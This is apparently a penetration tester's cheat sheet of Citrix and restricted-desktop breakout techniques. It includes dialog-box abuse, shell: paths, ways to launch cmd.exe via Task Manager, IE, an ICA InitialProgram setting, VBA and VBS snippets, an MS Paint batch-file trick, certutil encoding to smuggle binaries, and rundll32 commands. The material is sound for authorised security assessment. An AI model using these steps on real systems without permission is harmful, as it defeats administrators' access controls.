# Citrix Breakout Techniques

## Getting a Dialogue Box

- Save as / Open as 
- Print features
- Right click and open any apps you have access to , see if any of the functionality opens up dialogue boxes to play with



## Abusing Dialog Boxes

- Crate New Files
  - Create batch files
- Create shortcuts to "%WINDIR%\system32"
- Open new explorer windows 
- Properties > Open File Location
- enter file paths
  - //127.0.0.1/C$
  - C:\

### Folder Paths in shortcut links

- right click > Properties > Target 

### Folder Paths File Protocol

file:///c:/windows/system32/

### Folder Paths UNC 

\\127.0.0.1\c$\Windows\System32

## Help Dialog

- Windows + F1 
- Search for command prompt and get help to load a command prompt
- Search for other things that could open an explorer, or a link to a website that loads IE
- View Source > Notepad
- Print > Print Dialog

## Windows Search

- Dialog box
- search for string
- click custom
- add search path for C:
- expand C > Right click sub directory > Include in Library > Create new library

## Environment Variables

```
%ALLUSERSPROFILE%
%APPDATA%
%CommonProgramFiles%
%COMMONPROGRAMFILES(x86)%
%COMPUTERNAME%
%COMSPEC%
%HOMEDRIVE%
%HOMEPATH%
%LOCALAPPDATA%
%LOGONSERVER%
%PATH%
%PATHEXT%
%ProgramData%
%ProgramFiles%
%ProgramFiles(x86)%
%PROMPT%
%PSModulePath%
%Public%
%SYSTEMDRIVE%
%SYSTEMROOT%
%TEMP%
%TMP%
%USERDOMAIN%
%USERNAME%
%USERPROFILE%
%WINDIR%
shell:Administrative Tools
shell:DocumentsLibrary
shell:Librariesshell:UserProfiles
shell:Personal
shell:SearchHomeFolder
shell:System shell:NetworkPlacesFolder
shell:SendTo
shell:UserProfiles
shell:Common Administrative Tools
shell:MyComputerFolder
shell:InternetFolder
```

```
about:
data:
ftp:
mailto:
news:
res:
telnet:
view-source:
```

```
\\127.0.0.1\c$\Windows\system32
```

## Command Shell

- cmd.exe
- command.com
- powershell.exe



- Windows + Run 
- File browser
- drag + drop
- Hyperlink/Shortcut 
- Task Manager > New Task > Run
- Task Scheduler > New task to run cmd.exe

- cmd.exe /C 
- cmd.exe /K



### MS Paint 



```
1st: R: 10, G: 0, B: 0
2nd: R: 13, G: 10, B: 13
3rd: R: 100, G: 109, B: 99
4th: R: 120, G: 101, B: 46
5th: R: 0, G: 0, B: 101
6th: R: 0, G: 0, B: 0
```

- Save as 24-bit bitmap
- Change extension to bat and run

### FTP

- !dir

## Temporary Directories

- C:\Users\User\AppData\Local\temp
- C:\temp

## IE 

- Address Bar > file://
- Menus 
  - help
  - print
  - search
- Right click > View Source > notepad
- Right click > save picture as > Explorer
- Set homepage to cmd.exe
- F12 > File  > Menu > Customize internet explorer view source > cmd.exe 
- Certificate > Import > IE 
- Active X plugins
- Browser Exploit 



## Office

- VBA Macro

```
Sub OpenCMD()
Shell “CMD /K C:\windows\system32\cmd.exe”, vbNormalFocus
End Sub
```



- ActiveX Controls

- XP command shell
- Dialog box and shortcut exploitation

## Modify ICA 

```
InitialProgram=cmd.exe

```

## Device Passthrough

- RDP + Citrix 

### CertUTIL

Good way of getting tools on if you only have copy and paste text.

Use certutil to turn the file into base64, copy it then use certutil to turn it back



```
certutil -encode cmd.exe cmd.txt
certutil -decode cmd.txt cmd.exe 
```



## System Powertools

```
mmc.exe
mstsc.exe
regedit.exe
taskmgr.exe
control.exe
rundll32.exe
dxdiag.exe
msconfig.exe
eventvwr.exe
systeminfo.exe
msinfo32.exe
osk.exe
at.exe
taskschd.msc
wmic.exe
qwinsta.exe
tasklist.exe
```

## Bypass File Type Restrictions

`*.exe`

`*`

`*.*`

## Bypas File Execution 

- Right click > Open 
- File protocol handlers in address bar 
- File shortcuts
- drag + drop execution

## Rundll32.exe

used to execute dll functions from the command line, including native API calls to management consoles



```
Add/Remove Programs: RunDll32.exe shell32.dll,Control_RunDLL appwiz.cpl,,0Content Advisor
Control Panel: RunDll32.exe shell32.dll,Control_RunDLL
Device Manager: RunDll32.exe devmgr.dll DeviceManager_Execute
Folder Options – General: RunDll32.exe shell32.dll,Options_RunDLL 0
Folder Options – Search: RunDll32.exe shell32.dll,Options_RunDLL 2
Forgotten Password Wizard:  RunDll32.exe keymgr.dll,PRShowSaveWizardExW
System Properties: Advanced: RunDll32.exe shell32.dll,Control_RunDLL sysdm.cpl,,4
Taskbar Properties: RunDll32.exe shell32.dll,Options_RunDLL 1
User Accounts: RunDll32.exe shell32.dll,Control_RunDLL nusrmgr.cpl
Windows Firewall: RunDll32.exe shell32.dll,Control_RunDLL firewall.cpl
```



## Shortcuts

### Accessibility Shortcuts

```
Sticky keys - Shift X5
Mouse keys - Shift + Alt + Numlock
High contrast - Shift + Alt + printscn
Toggle Keys - Numlock X 5seconds
Filter keys - Right SHIFT X 12 seconds
WINDOWS+F1 – Windows Search
WINDOWS+D – Show Desktop
WINDOWS+E – Launch Windows Explorer
WINDOWS+R – Run
WINDOWS+U – Ease of Access Centre
WINDOWS+F – Search
SHIFT+F10 – Context Menu
CTRL+SHIFT+ESC – Task Manager
CTRL+ALT+DEL – Splash screen on newer Windows versions
F1 – Help
F3 – Search
F6 – Address Bar
F11 – Toggle full screen within Internet Explorer
CTRL+H – Internet Explorer History
CTRL+T – Internet Explorer – New Tab
CTRL+N – Internet Explorer – New Page
CTRL+O – Open File
CTRL+S – Save
CTRL+N – New

```

###  RDP Shortcuts

```
CTRL+ALT+END – Opens Windows Security dialog box
CTRL+ALT+BREAK – Switches between windowed and full-screen
ALT+INSERT – Cycles through windows
ALT+HOME – Displays start menu
ALT+DELETE – Displays control / context menu
CTRL+ALT+NUMBER PAD MINUS – Takes screenshot of active window onto RDP clipboard
CTRL+ALT+NUMBER PAD PLUS – Takes screenshot of entire RDP session onto RDP clipboard
```

### Citrix Shortcuts

```
SHIFT+F1 – Displays Windows Task List
SHIFT+F2 – Toggles title bar
SHIFT+F3 – Closes remote application / Citrix connection
CTRL+F1 – Displays Windows NT Security desktop
CTRL+F2 – Displays remote task list or Start Menu
CTRL+F3 – Displays task manager
ALT+F2 – Cycles through maximised and minimised windows
ALT+PLUS – Cycles through open windows
ALT+MINUS – Cycles through open windows (reverse)
```

## VBS Script

```
set objApp = CreateObject(“WScript.Shell”)
objApp.Run “CMD C:\”
```

# References

https://www.pentestpartners.com/security-blog/breaking-out-of-citrix-and-other-restricted-desktop-environments/

https://blog.netspi.com/breaking-out-of-applications-deployed-via-terminal-services-citrix-and-kiosks/#folderpathrestrictions